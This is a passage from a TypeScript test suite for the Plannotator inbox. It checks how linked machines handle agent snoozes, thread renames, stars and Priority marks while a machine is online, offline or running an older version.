    try {
      expect((await call(client, "not-an-id", inSoon())).content[0]!.text).toBe("thread_not_found: No thread not-an-id.");
      expect((await call(client, "", inSoon())).content[0]!.text).toBe("validation_error: thread_id: required.");
      expect((await call(client, "msg_01K0000000000000000000000C", inSoon())).content[0]!.text).toStartWith("machine_offline: ");
    } finally {
      await client.close().catch(() => {});
      inbox.stop();
    }
  });

  test("a home machine that still refuses a lapsed time leaves its notice: the person hears, since it may still be hiding the thread", async () => {
    await withDoor("plannotator-snooze-agent-older-home-", "msg_01K0000000000000000000000D", true, { snooze: () => Response.json({ error: "That time has passed.", code: "snooze_past" }, { status: 409 }) }, async (inbox, client) => {
      expect((await call(client, "msg_01K0000000000000000000000D", inSoon())).content[0]!.text).toBe("snooze_past: That time has passed.");
      expect((await outboxOf(inbox.port)).notices).toHaveLength(1);
    });
  });

  test("the person moved a snooze earlier while its machine was away, and that time passed: it comes back, marked, not hidden for the old time", async () => {
    const dataA = scratch("plannotator-snooze-lapse-a-");
    const dataB = scratch("plannotator-snooze-lapse-b-");
    const a = await start(dataA);
    let b = await start(dataB);
    const closing: Client[] = [];
    try {
      const offered = (await (await fetch(`http://127.0.0.1:${b.port}/api/inbox/machines/offer`, { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" })).json()) as Json;
      expect((await fetch(`http://127.0.0.1:${a.port}/api/inbox/machines/link`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ link: offered.link, address: `http://127.0.0.1:${b.port}`, back: `http://127.0.0.1:${a.port}` }) })).status).toBe(201);
      const onB = await mcp(b.port);
      const project = scratch("plannotator-snooze-lapse-project-");
      const asked = async (session: string) => ((await onB.callTool({ name: "send_message", arguments: { project_path: project, agent_session: session, body: "Plain news" } })) as { structuredContent: { thread_id: string } }).structuredContent.thread_id;
      const moved = await asked("ses_moved");
      const undone = await asked("ses_undone");
      const agents = await asked("ses_agents");
      const quiet = await asked("ses_quiet");
      await onB.close();
      for (const thread of [moved, undone, agents, quiet]) await waitFor("B's thread on A", () => rowOn(a.port, thread));
      const peer = ((await (await fetch(`http://127.0.0.1:${a.port}/api/inbox/machines`)).json()) as Json).machines.find((m: Json) => !m.self).id as string;
      const onA = await mcp(a.port);
      closing.push(onA);
      let key = 0;
      const person = (thread: string, until: string, at?: string, idempotency_key = `person-${key++}`) => fetch(`http://127.0.0.1:${a.port}/api/inbox/m/${peer}/threads/${thread}/snooze`, { method: "POST", headers: { "Content-Type": "application/json", "X-Plannotator-Thread": thread }, body: JSON.stringify({ idempotency_key, until, at }) });
      const inMonth = (days = 30) => new Date(Date.now() + days * 86_400_000).toISOString();
      const firstAt: Record<string, string> = {};
      for (const thread of [moved, undone, agents]) {
        const placed = await person(thread, inMonth());
        expect(placed.status).toBe(200);
        firstAt[thread] = ((await placed.json()) as Json).snoozed.at;
      }
      // Already gone when asked: refused now, nothing held, as it always was.
      expect((await person(moved, new Date(Date.now() - 60_000).toISOString())).status).toBe(409);
      expect((await outboxOf(a.port)).waiting).toEqual([]);

      b.stop();
      await waitFor("B offline on A", async () => ((await (await fetch(`http://127.0.0.1:${a.port}/api/inbox/machines`)).json()) as Json).machines.some((m: Json) => !m.self && m.state === "offline"), 30_000);
      // Room for every write below to land before this time, on a slow machine too; the test waits for the time itself.
      const soon = new Date(Date.now() + 10_000).toISOString();
      expect((await person(moved, soon, undefined, "person-moved")).status).toBe(202);
      expect((await person(undone, inMonth(40))).status).toBe(202);
      expect((await person(undone, soon, firstAt[undone])).status).toBe(202);
      expect((await call(onA, agents, soon)).structuredContent!.held).toEqual(expect.stringMatching(/^Waiting for /));
      expect((await person(quiet, soon)).status).toBe(202);
      await Bun.sleep(Date.parse(soon) - Date.now() + 100);

      // The window retries a write it holds, past that time too: still the held one, never refused here.
      const retry = await person(moved, soon, undefined, "person-moved");
      expect(retry.status).toBe(202);
      expect(retry.headers.get("Idempotent-Replayed")).toBe("true");

      b = await start(dataB);
      await waitFor("the held writes settled", async () => (await outboxOf(a.port)).waiting.length === 0, 45_000);
      expect((await outboxOf(a.port)).notices).toEqual([]);
      const home = b.store.snoozes();
      for (const thread of [moved, undone, agents]) expect(home.find((s) => s.thread_id === thread)!.until).toBe(new Date(soon).toISOString());
      expect(home.some((s) => s.thread_id === quiet)).toBe(false);
      expect([...b.store.snoozedThreads()]).toEqual([]);
      // Marked as back, as a return on time is.
      const rows = ((await (await fetch(`http://127.0.0.1:${b.port}/api/inbox/threads?snoozed=exclude`)).json()) as Json).sections.flatMap((section: Json) => section.threads) as Json[];
      for (const thread of [moved, undone, agents]) expect(rows.find((row) => row.thread_id === thread)?.snooze_back).toBe(new Date(soon).toISOString());
      expect(rows.find((row) => row.thread_id === quiet)?.snooze_back ?? null).toBeNull();
    } finally {
      for (const client of closing) await client.close().catch(() => {});
      a.stop();
      b.stop();
    }
  }, 120_000);

  test("a held write says what the window's does, by the machine's state", () => {
    for (const state of ["online", "connecting", "offline", "needs_update"] as const) {
      expect([state, machineHeldWords("Mini", state)]).toEqual([state, heldWords({ name: "Mini", state })]);
    }
  });

  test("this Inbox restarted with the home machine away: the agent hears the thread may be there, not that it does not exist; a time that lapses while it is away settles with no notice", async () => {
    const dataA = scratch("plannotator-snooze-agent-restart-a-");
    const dataB = scratch("plannotator-snooze-agent-restart-b-");
    let a = await start(dataA);
    let b = await start(dataB);
    const clients: Client[] = [];
    try {
      const offered = (await (await fetch(`http://127.0.0.1:${b.port}/api/inbox/machines/offer`, { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" })).json()) as Json;
      expect((await fetch(`http://127.0.0.1:${a.port}/api/inbox/machines/link`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ link: offered.link, address: `http://127.0.0.1:${b.port}`, back: `http://127.0.0.1:${a.port}` }) })).status).toBe(201);
      const onB = await mcp(b.port);
      const project = scratch("plannotator-snooze-agent-restart-project-");
      const asked = (await onB.callTool({ name: "send_message", arguments: { project_path: project, agent_session: "ses_b", body: "Plain news" } })) as { structuredContent: { thread_id: string; message_id: string } };
      const reply = (await onB.callTool({ name: "send_message", arguments: { project_path: project, agent_session: "ses_b", body: "More news", reply_to: asked.structuredContent.message_id } })) as { structuredContent: { thread_id: string; message_id: string } };
      const thread = asked.structuredContent.thread_id;
      expect(reply.structuredContent.thread_id).toBe(thread);
      await onB.close();
      await waitFor("B's thread on A", () => rowOn(a.port, thread));
      const name = ((await (await fetch(`http://127.0.0.1:${a.port}/api/inbox/machines`)).json()) as Json).machines.find((m: Json) => !m.self).name as string;
      const onA = await mcp(a.port);
      clients.push(onA);

      // A message that is not the thread's own id, on another machine: its thread there, as send_message finds it.
      expect((await call(onA, reply.structuredContent.message_id, inSoon())).content[0]!.text).toMatch(new RegExp(`^Thread ${reply.structuredContent.message_id} on .+ is snoozed until `));
      expect((await call(onA, thread, null)).content[0]!.text).not.toStartWith("thread_not_found");

      // Away, a time that runs out before it is back: the person's own snooze and the agent's both end quietly.
      b.stop();
      await waitFor("B offline on A", async () => ((await (await fetch(`http://127.0.0.1:${a.port}/api/inbox/machines`)).json()) as Json).machines.some((m: Json) => !m.self && m.state === "offline"), 30_000);
      const soon = () => new Date(Date.now() + 5_000).toISOString();
      const last = Date.now() + 5_000;
      const peer = ((await (await fetch(`http://127.0.0.1:${a.port}/api/inbox/machines`)).json()) as Json).machines.find((m: Json) => !m.self).id as string;
      expect((await call(onA, thread, soon())).structuredContent!.held).toEqual(expect.stringMatching(/^Waiting for /));
      const own = await fetch(`http://127.0.0.1:${a.port}/api/inbox/m/${peer}/threads/${thread}/snooze`, { method: "POST", headers: { "Content-Type": "application/json", "X-Plannotator-Thread": thread }, body: JSON.stringify({ idempotency_key: "own-held", until: soon() }) });
      expect(own.status).toBe(202);
      expect((await outboxOf(a.port)).waiting).toHaveLength(2);
      await Bun.sleep(Math.max(0, last - Date.now()) + 5_000);

      // This Inbox restarts with B still away: B's rows are not known. Not "no such thread".
      await onA.close();
      clients.pop();
      a.stop();
      a = await start(dataA);
      const onA2 = await mcp(a.port);
      clients.push(onA2);
      const unknown = await call(onA2, thread, inSoon());
      expect(unknown.isError).toBe(true);
      expect(unknown.content[0]!.text).toBe(`machine_offline: This thread may be on ${name}, whose threads are not known yet (away or still connecting). Nothing changed.`);

      // B is back: both held snoozes reach it past their time, are not applied, and leave no notice. The thread is found again.
      b = await start(dataB);
      await waitFor("the held snoozes settled", async () => (await outboxOf(a.port)).waiting.length === 0, 45_000);
      expect((await outboxOf(a.port)).notices).toEqual([]);
      expect(b.store.snoozes()).toEqual([]);
      await waitFor("B's thread on A again", () => rowOn(a.port, thread));
      expect((await call(onA2, thread, inSoon())).isError).toBeUndefined();
    } finally {
      for (const client of clients) await client.close().catch(() => {});
      a.stop();
      b.stop();
    }
  }, 120_000);

  test("a thread two linked machines claim goes to neither, and an id no machine lists is not found", async () => {
    const thread = "msg_01K00000000000000000000002";
    const seen: string[] = [];
    const first = olderDoor("ibx_01K00000000000000000000002", thread, seen, true);
    const second = olderDoor("ibx_01K00000000000000000000003", thread, seen, true);
    const dataDir = scratch("plannotator-snooze-agent-clash-");
    linkTo(dataDir, [{ id: "ibx_01K00000000000000000000002", port: first.port as number }, { id: "ibx_01K00000000000000000000003", port: second.port as number }]);
    const inbox = await start(dataDir);
    const client = await mcp(inbox.port);
    try {
      await waitFor("both machines' lists", async () => ((await (await fetch(`http://127.0.0.1:${inbox.port}/api/inbox/machines`)).json()) as Json).machines.filter((m: Json) => !m.self && m.snoozes === true).length === 2);
      const clash = await call(client, thread, inSoon());
      expect(clash.content[0]!.text).toStartWith("machine_conflict: ");
      const none = await call(client, "msg_01K00000000000000000000099", inSoon());
      expect(none.content[0]!.text).toStartWith("thread_not_found: ");
      expect(none.content[0]!.text).toContain("use the thread's id, not a message's");
      expect(seen.some((line) => line.includes("snooze"))).toBe(false);
    } finally {
      await client.close().catch(() => {});
      inbox.stop();
      first.stop(true);
      second.stop(true);
    }
  });
});

describe("an agent's rename_thread of a linked machine's thread", () => {
  const dirs: string[] = [];
  const sandboxWas = process.env.PLANNOTATOR_TEST_SANDBOX;
  beforeAll(() => {
    process.env.PLANNOTATOR_TEST_SANDBOX = "1";
  });
  afterAll(() => {
    if (sandboxWas === undefined) delete process.env.PLANNOTATOR_TEST_SANDBOX;
    else process.env.PLANNOTATOR_TEST_SANDBOX = sandboxWas;
    for (const dir of dirs) rmSync(dir, { recursive: true, force: true });
  });
  const scratch = (prefix: string) => {
    const dir = realpathSync(mkdtempSync(join(tmpdir(), prefix)));
    dirs.push(dir);
    return dir;
  };
  const start = (dataDir: string) => startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale: scriptedTailscale().run });
  const mcp = async (port: number) => {
    const client = new Client({ name: "inbox-machines-rename", version: "1.0.0" });
    await client.connect(new StreamableHTTPClientTransport(new URL(`http://127.0.0.1:${port}/mcp`)));
    return client;
  };
  type Renamed = { isError?: boolean; content: { text: string }[]; structuredContent?: Json };
  const call = async (client: Client, args: Json) => (await client.callTool({ name: "rename_thread", arguments: { agent_session: "ses_a", agent_host: "claude-code", ...args } })) as Renamed;
  const rowOn = async (port: number, id: string) => JSON.stringify(((await (await fetch(`http://127.0.0.1:${port}/api/inbox/threads?archived=exclude&machines=1`)).json()) as Json).sections.flatMap((s: Json) => s.threads)).includes(id);

  test("the agent on A renames B's thread: it is renamed on B, as that agent's rename, and B routes by the new name", async () => {
    const a = await start(scratch("plannotator-rename-agent-a-"));
    const b = await start(scratch("plannotator-rename-agent-b-"));
    const clients: Client[] = [];
    try {
      const offered = (await (await fetch(`http://127.0.0.1:${b.port}/api/inbox/machines/offer`, { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" })).json()) as Json;
      const linked = await fetch(`http://127.0.0.1:${a.port}/api/inbox/machines/link`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ link: offered.link, address: `http://127.0.0.1:${b.port}`, back: `http://127.0.0.1:${a.port}` }) });
      expect(linked.status).toBe(201);
      const onB = await mcp(b.port);
      const onA = await mcp(a.port);
      clients.push(onA, onB);
      const project = scratch("plannotator-rename-agent-project-");
      const sent = (await onB.callTool({ name: "send_message", arguments: { project_path: project, agent_session: "ses_b", body: "Tide notes", thread: "Harbor tides" } })) as { structuredContent: { thread_id: string } };
      const thread = sent.structuredContent.thread_id;
      await waitFor("B's thread on A", () => rowOn(a.port, thread));

      const renamed = await call(onA, { thread_id: thread, name: "Tide table", subject: "Scope: spring tides" });
      expect(renamed.isError).toBeUndefined();
      expect(renamed.structuredContent).toMatchObject({ thread_id: thread, thread_name: "Tide table", subject: "Scope: spring tides" });
      expect(renamed.content[0]!.text).toMatch(new RegExp(`^Thread ${thread} on .+ updated: `));
      // On B's store, as the agent's rename; nothing on A.
      const root = b.store.message(thread)!;
      expect([root.thread_name, root.subject]).toEqual(["Tide table", "Scope: spring tides"]);
      expect(root.named_by).toMatchObject({ kind: "agent", session: "ses_a", message_id: thread });
      expect(a.store.message(thread)).toBeNull();
      expect([b.store.threadRoutedBy(root.project_id, "Tide table"), b.store.threadRoutedBy(root.project_id, "Harbor tides")]).toEqual([thread, thread]);
    } finally {
      for (const client of clients) await client.close().catch(() => {});
      a.stop();
      b.stop();
    }
  }, 120_000);

  test("a linked machine too old to take it: refused in plain words, nothing sent or held", async () => {
    const OLD = "ibx_01K00000000000000000000011";
    const thread = "msg_01K00000000000000000000011";
    const seen: string[] = [];
    const door = Bun.serve({
      hostname: "127.0.0.1",
      port: 0,
      idleTimeout: 0,
      fetch(req) {
        const route = new URL(req.url).pathname.replace("/api/inbox/device/", "");
        seen.push(`${req.method} ${route}`);
        if (route === "health") return Response.json({ ok: true, inbox_id: OLD, machine_links: 1, version: "0.28.45" });
        if (route === "events") return new Response(new ReadableStream({ start: (c) => c.enqueue(new TextEncoder().encode(`event: hello\ndata: {"cursor":0}\n\n`)) }), { headers: { "Content-Type": "text/event-stream" } });
        if (route === "threads") return Response.json({ cursor: 0, sections: [{ id: "new", threads: [{ thread_id: thread, project: { id: "prj_x" }, resolved_at: null }] }], projects: [], marks: ["thread-name"] });
        return Response.json({ code: "device_route_not_found", error: "Not a phone route." }, { status: 404 });
      },
    });
    const dataDir = scratch("plannotator-rename-agent-older-");
    mkdirSync(join(dataDir, "inbox"), { recursive: true });
    const links = [{ id: OLD, name: "Mini 1", token: "tok_0", transport: { kind: "tailnet", url: `http://127.0.0.1:${door.port}` }, device_id: null, linked_at: "2026-10-30T00:00:00Z" }];
    writeFileSync(join(dataDir, "inbox", "machines.json"), JSON.stringify({ v: 1, self: { id: "ibx_01K00000000000000000000009" }, links }), { mode: 0o600 });
    const inbox = await start(dataDir);
    const client = await mcp(inbox.port);
    try {
      await waitFor("the older machine's list", async () => ((await (await fetch(`http://127.0.0.1:${inbox.port}/api/inbox/machines`)).json()) as Json).machines.some((m: Json) => m.id === OLD && m.list_cursor !== null));
      const refused = await call(client, { thread_id: thread, name: "Tide table" });
      expect(refused.isError).toBe(true);
      expect(refused.content[0]!.text).toBe("machine_needs_update: Update Plannotator on Mini 1: it cannot rename threads for agents yet. Nothing changed.");
      // Nor may it move one to Done: that machine would archive it, unread or not.
      const done = (await client.callTool({ name: "resolve_message", arguments: { message_id: thread, agent_session: "ses_a" } })) as { isError?: boolean; content: { text: string }[] };
      expect([done.isError, done.content[0]!.text]).toEqual([true, "machine_needs_update: Update Plannotator on Mini 1: agents cannot move its threads to Done yet. Nothing changed."]);
      expect(seen.some((line) => line.endsWith("/resolve"))).toBe(false);
      expect(seen.some((line) => line.endsWith("/name"))).toBe(false);
      expect(await (await fetch(`http://127.0.0.1:${inbox.port}/api/inbox/outbox`)).json()).toMatchObject({ waiting: [], notices: [] });
    } finally {
      await client.close().catch(() => {});
      inbox.stop();
      door.stop(true);
    }
  });

  test("a bad name or subject for a linked machine's thread is refused here, in the words a thread here gets, nothing sent or held", async () => {
    const FAR = "ibx_01K00000000000000000000012";
    const thread = "msg_01K00000000000000000000012";
    const seen: string[] = [];
    const door = Bun.serve({
      hostname: "127.0.0.1",
      port: 0,
      idleTimeout: 0,
      fetch(req) {
        const route = new URL(req.url).pathname.replace("/api/inbox/device/", "");
        seen.push(`${req.method} ${route}`);
        if (route === "health") return Response.json({ ok: true, inbox_id: FAR, machine_links: 1, version: "0.28.45" });
        if (route === "events") return new Response(new ReadableStream({ start: (c) => c.enqueue(new TextEncoder().encode(`event: hello\ndata: {"cursor":0}\n\n`)) }), { headers: { "Content-Type": "text/event-stream" } });
        if (route === "threads") return Response.json({ cursor: 0, sections: [{ id: "new", threads: [{ thread_id: thread, project: { id: "prj_x" }, resolved_at: null }] }], projects: [], marks: ["thread-name", "agent-rename"] });
        return Response.json({ code: "device_route_not_found", error: "Not a phone route." }, { status: 404 });
      },
    });
    const dataDir = scratch("plannotator-rename-agent-bad-");
    mkdirSync(join(dataDir, "inbox"), { recursive: true });
    const links = [{ id: FAR, name: "Mini 2", token: "tok_0", transport: { kind: "tailnet", url: `http://127.0.0.1:${door.port}` }, device_id: null, linked_at: "2026-10-30T00:00:00Z" }];
    writeFileSync(join(dataDir, "inbox", "machines.json"), JSON.stringify({ v: 1, self: { id: "ibx_01K00000000000000000000009" }, links }), { mode: 0o600 });
    const inbox = await start(dataDir);
    const client = await mcp(inbox.port);
    try {
      await waitFor("the linked machine's list", async () => ((await (await fetch(`http://127.0.0.1:${inbox.port}/api/inbox/machines`)).json()) as Json).machines.some((m: Json) => m.id === FAR && m.list_cursor !== null));
      const sent = (await client.callTool({ name: "send_message", arguments: { project_path: scratch("plannotator-rename-agent-bad-project-"), agent_session: "ses_a", body: "Tide notes", thread: "Harbor tides" } })) as { structuredContent: { thread_id: string } };
      const here = sent.structuredContent.thread_id;
      for (const bad of [{ name: "Tide\ntable" }, { name: "x".repeat(121) }, { subject: "Scope:\nspring tides" }]) {
        const refusedHere = await call(client, { thread_id: here, ...bad });
        const refusedThere = await call(client, { thread_id: thread, ...bad });
        expect(refusedHere.isError).toBe(true);
        expect(refusedThere.isError).toBe(true);
        expect(refusedThere.content[0]!.text).toBe(refusedHere.content[0]!.text);
        expect(refusedThere.content[0]!.text).toStartWith("validation_error: ");
      }
      expect(seen.some((line) => line.endsWith("/name"))).toBe(false);
      expect(await (await fetch(`http://127.0.0.1:${inbox.port}/api/inbox/outbox`)).json()).toMatchObject({ waiting: [], notices: [] });
    } finally {
      await client.close().catch(() => {});
      inbox.stop();
      door.stop(true);
    }
  });
});

describe("a star or Priority on a linked machine's thread lives on that machine (approval inbox-linked-marks)", () => {
  const dirs: string[] = [];
  const sandboxWas = process.env.PLANNOTATOR_TEST_SANDBOX;
  beforeAll(() => {
    process.env.PLANNOTATOR_TEST_SANDBOX = "1";
  });
  afterAll(() => {
    if (sandboxWas === undefined) delete process.env.PLANNOTATOR_TEST_SANDBOX;
    else process.env.PLANNOTATOR_TEST_SANDBOX = sandboxWas;
    for (const dir of dirs) rmSync(dir, { recursive: true, force: true });
  });
  const scratch = (prefix: string) => {
    const dir = realpathSync(mkdtempSync(join(tmpdir(), prefix)));
    dirs.push(dir);
    return dir;
  };
  const start = (dataDir: string) => startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale: scriptedTailscale().run });
  const at = (port: number) => `http://127.0.0.1:${port}`;
  const list = async (port: number) => (await (await fetch(`${at(port)}/api/inbox/threads?archived=exclude&snoozed=exclude&machines=1`)).json()) as Json;
  /** The Starred rows of a merged list, each with the machine that holds it. */
  const starred = async (port: number) => ((await list(port)).pins as Json[]).map((row) => [row.thread_id, row.machine]);
  // A's window: its Origin and the page's session (a bare call is an agent's).
  const post = async (port: number, path: string, body: Json) => {
    const health = (await (await fetch(`${at(port)}/api/inbox/health`)).json()) as Json;
    return fetch(`${at(port)}${path}`, { method: "POST", headers: { "Content-Type": "application/json", Origin: at(port) }, body: JSON.stringify({ serverSession: health.serverSession, ...body }) });
  };
  let keys = 0;
  /** A's window writing to B through the forward, with the key the window adds. */
  const forward = (port: number, machine: string, route: string, body: Json) => post(port, `/api/inbox/m/${machine}/${route}`, { idempotency_key: `window-star-${++keys}`, ...body });

  test("starred from A, it is stored on B and shows on both; unstarred on B, A follows; order and Undo go to B; B away, it waits and lands", async () => {
    const dataA = scratch("plannotator-star-linked-a-");
    const dataB = scratch("plannotator-star-linked-b-");
    const a = await start(dataA);
    let b = await start(dataB);
    let client: Client | null = null;
    try {
      const offered = (await (await fetch(`${at(b.port)}/api/inbox/machines/offer`, { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" })).json()) as Json;
      const linked = await fetch(`${at(a.port)}/api/inbox/machines/link`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ link: offered.link, address: at(b.port), back: at(a.port) }) });
      expect(linked.status).toBe(201);
      const bId = (JSON.parse(readFileSync(join(dataA, "inbox", "machines.json"), "utf8")) as Json).links[0].id as string;
      client = new Client({ name: "inbox-machines-star", version: "1.0.0" });
      await client.connect(new StreamableHTTPClientTransport(new URL(`${at(b.port)}/mcp`)));
      const project = scratch("plannotator-star-linked-project-");
      const send = async (body: string) => ((await client!.callTool({ name: "send_message", arguments: { project_path: project, agent_session: "ses_b", body } })) as { structuredContent: { thread_id: string } }).structuredContent.thread_id;
      const one = await send("First news");
      const two = await send("Second news");
      await waitFor("B's threads on A", async () => JSON.stringify((await list(a.port)).sections).includes(two));
      const view = async () => (((await (await fetch(`${at(a.port)}/api/inbox/machines`)).json()) as Json).machines as Json[]).find((m) => m.id === bId)!;
      expect((await view()).marks).toContain("star");
      expect((await view()).marks).toEqual(expect.arrayContaining(["priority", "priority-add"]));

      // Starred from A: one copy, on B. A's answer comes after its list of B was read, so its next read shows the star.
      expect((await forward(a.port, bId, `threads/${one}/pin`, { pinned: true })).status).toBe(200);
      expect(b.store.pins().map((pin) => pin.thread_id)).toEqual([one]);
      expect(a.store.pins()).toEqual([]);
      expect(existsSync(join(dataA, "inbox", "pins.json"))).toBe(false);
      expect(await starred(a.port)).toEqual([[one, bId]]);
      expect(await starred(b.port)).toEqual([[one, bId]]);

      // Unstarred in B's own window: A's list follows, with no write of A's.
      expect((await post(b.port, `/api/inbox/threads/${one}/pin`, { pinned: false })).status).toBe(200);
      await waitFor("the star gone on A", async () => (await starred(a.port)).length === 0);

      // Move and Undo from A act on B's order.
      for (const id of [one, two]) expect((await forward(a.port, bId, `threads/${id}/pin`, { pinned: true })).status).toBe(200);
      expect((await forward(a.port, bId, "pins", { order: [two, one] })).status).toBe(200);
      expect(b.store.pins().map((pin) => pin.thread_id)).toEqual([two, one]);
      const pinnedAt = b.store.pins()[1]!.pinned_at;
      expect((await forward(a.port, bId, `threads/${one}/pin`, { pinned: false })).status).toBe(200);
      expect((await forward(a.port, bId, "pins", { restore: { thread_id: one, index: 1, pinned_at: pinnedAt } })).status).toBe(200);
      expect(b.store.pins().map((pin) => [pin.thread_id, pin.pinned_at])).toEqual([[two, expect.any(String)], [one, pinnedAt]]);
      expect(await starred(a.port)).toEqual([[two, bId], [one, bId]]);

      // B away: the star waits (202, nothing drawn here) and lands when B is back.
      expect((await forward(a.port, bId, `threads/${two}/pin`, { pinned: false })).status).toBe(200);
      await client.close();
      client = null;
      b.stop();
      await waitFor("B offline on A", async () => (await view()).state === "offline", 30_000);
      const held = await forward(a.port, bId, `threads/${two}/pin`, { pinned: true });
      expect(held.status).toBe(202);
      expect(a.store.pins()).toEqual([]);
      b = await start(dataB);
      await waitFor("the held star on B", () => b.store.pins().some((pin) => pin.thread_id === two), 45_000);
      await waitFor("the star on A", async () => JSON.stringify(await starred(a.port)) === JSON.stringify([[one, bId], [two, bId]]), 15_000);
    } finally {
      await client?.close().catch(() => {});
      a.stop();
      b.stop();
    }
  }, 120_000);

  test("Add to and Remove from Priority on a linked thread are kept on B and drawn on both; B away, a Remove waits and lands", async () => {
    const dataA = scratch("plannotator-priority-linked-a-");
    const dataB = scratch("plannotator-priority-linked-b-");
    const a = await start(dataA);
    let b = await start(dataB);
    let client: Client | null = null;
    try {
      const offered = (await (await fetch(`${at(b.port)}/api/inbox/machines/offer`, { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" })).json()) as Json;
      const linked = await fetch(`${at(a.port)}/api/inbox/machines/link`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ link: offered.link, address: at(b.port), back: at(a.port) }) });
      expect(linked.status).toBe(201);
      const bId = (JSON.parse(readFileSync(join(dataA, "inbox", "machines.json"), "utf8")) as Json).links[0].id as string;
      client = new Client({ name: "inbox-machines-priority", version: "1.0.0" });
      await client.connect(new StreamableHTTPClientTransport(new URL(`${at(b.port)}/mcp`)));
      const project = scratch("plannotator-priority-linked-project-");
      const send = async (body: string) => ((await client!.callTool({ name: "send_message", arguments: { project_path: project, agent_session: "ses_b", body } })) as { structuredContent: { thread_id: string } }).structuredContent.thread_id;
      const one = await send("First news");
      const two = await send("Second news");
      await waitFor("B's threads on A", async () => JSON.stringify((await list(a.port)).sections).includes(two));
      const view = async () => (((await (await fetch(`${at(a.port)}/api/inbox/machines`)).json()) as Json).machines as Json[]).find((m) => m.id === bId)!;
      /** A thread's `priority` as a merged list draws it. */
      const priorityOn = async (port: number, id: string) => ((await list(port)).sections as Json[]).flatMap((s) => s.threads as Json[]).find((row) => row.thread_id === id)?.priority ?? null;

      for (const id of [one, two]) b.store.rankPriority(id, { why: "Holds up the release" });
      const cleared = (id: string) => b.store.priorities().off.some((e) => e.thread_id === id);
      expect((await forward(a.port, bId, `threads/${one}/priority`, { priority: false })).status).toBe(200);
      expect([cleared(one), b.store.ranked(one)]).toEqual([true, false]);
      const add = await forward(a.port, bId, `threads/${one}/priority`, { priority: true });
      expect(add.status).toBe(200);
      expect([cleared(one), b.store.ranked(one)]).toEqual([false, true]);
      expect(b.store.priorities()).toMatchObject({ threads: [], added: [{ thread_id: one }] });
      expect(existsSync(join(dataA, "inbox", "priority.json"))).toBe(false);
      const added = async (port: number) => ((await list(port)).ranking as Json[]).filter((r) => r.added).map((r) => r.thread_id);
      await waitFor("the add on A", async () => (await added(a.port)).includes(one));
      expect(await added(b.port)).toEqual([one]);
      expect(await priorityOn(a.port, one)).toBeNull();
      expect(await priorityOn(b.port, one)).toBeNull();

      // B away: the Remove waits (202, nothing drawn here) and lands when B is back.
      await client.close();
      client = null;
      b.stop();
      await waitFor("B offline on A", async () => (await view()).state === "offline", 30_000);
      const held = await forward(a.port, bId, `threads/${two}/priority`, { priority: false });
      expect(held.status).toBe(202);
      b = await start(dataB);
      await waitFor("the held Remove on B", () => cleared(two), 45_000);
    } finally {
      await client?.close().catch(() => {});
      a.stop();
      b.stop();
    }
  }, 120_000);

  test("an older machine (its list names no marks): its stars are not drawn here and it is not offered a star; one that names `star` is; its Priority marks count for nothing", async () => {
    const thread = "msg_01K0000000000000000000000S";
    for (const marks of [undefined, ["star"]]) {
      const id = "ibx_01K0000000000000000000000S";
      const door = Bun.serve({
        hostname: "127.0.0.1",
        port: 0,
        idleTimeout: 0,
        fetch(req) {
          const route = new URL(req.url).pathname.replace("/api/inbox/device/", "");
          if (route === "health") return Response.json({ ok: true, inbox_id: id, machine_links: 1, version: "0.28.62" });
          if (route === "events") return new Response(new ReadableStream({ start: (c) => c.enqueue(new TextEncoder().encode(`event: hello\ndata: {"cursor":0}\n\n`)) }), { headers: { "Content-Type": "text/event-stream" } });
          const row = { ...LINKED_ROW, thread_id: thread, priority: { person: true, at: "2026-10-30T00:00:00Z", ask: null }, ...(marks ? { ranked: true } : {}) };
          const ranking = [{ thread_id: thread, name: "Old", project: "x", pinned: true, since: "2026-10-30T00:00:00Z", why: null, urgency: null, blocks: [], blocked_by: [] }];
          if (route === "threads") return Response.json({ cursor: 0, sections: [{ id: "new", threads: [row] }], projects: [], pins: [row], ...(marks ? { marks, ranking } : {}) });
          return Response.json({ code: "device_route_not_found", error: "Not a phone route." }, { status: 404 });
        },
      });
      const dataDir = scratch("plannotator-star-linked-older-");
      mkdirSync(join(dataDir, "inbox"), { recursive: true });
      writeFileSync(join(dataDir, "inbox", "machines.json"), JSON.stringify({ v: 1, self: { id: "ibx_01K00000000000000000000009" }, links: [{ id, name: "Mini", token: "tok_0", transport: { kind: "tailnet", url: at(door.port as number) }, device_id: null, linked_at: "2026-10-30T00:00:00Z" }] }), { mode: 0o600 });
      const inbox = await start(dataDir);
      try {
        const view = async () => (((await (await fetch(`${at(inbox.port)}/api/inbox/machines`)).json()) as Json).machines as Json[]).find((m) => m.id === id);
        await waitFor("that machine's list", async () => typeof (await view())?.list_cursor === "number");
        expect((await view())!.marks).toEqual(marks ?? []);
        expect(await starred(inbox.port)).toEqual(marks ? [[thread, id]] : []);
        await waitFor("the linked row", async () => JSON.stringify((await list(inbox.port)).sections).includes(thread));
        const read = await list(inbox.port);
        const far = (read.sections as Json[]).flatMap((s) => s.threads as Json[]).find((row) => row.thread_id === thread)!;
        expect([far.priority, far.ranked, read.ranking]).toEqual([null, undefined, []]);
      } finally {
        inbox.stop();
        door.stop(true);
      }
    }
  });
  test("tagged from A by name, B makes the tag and one tag of that name holds both machines' threads; out, rename and B away the same way", async () => {
    const dataA = scratch("plannotator-tags-linked-a-");
    const dataB = scratch("plannotator-tags-linked-b-");
    const a = await start(dataA);
    let b = await start(dataB);
    let client: Client | null = null;
    try {
      const offered = (await (await fetch(`${at(b.port)}/api/inbox/machines/offer`, { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" })).json()) as Json;
      const linked = await fetch(`${at(a.port)}/api/inbox/machines/link`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ link: offered.link, address: at(b.port), back: at(a.port) }) });
      expect(linked.status).toBe(201);
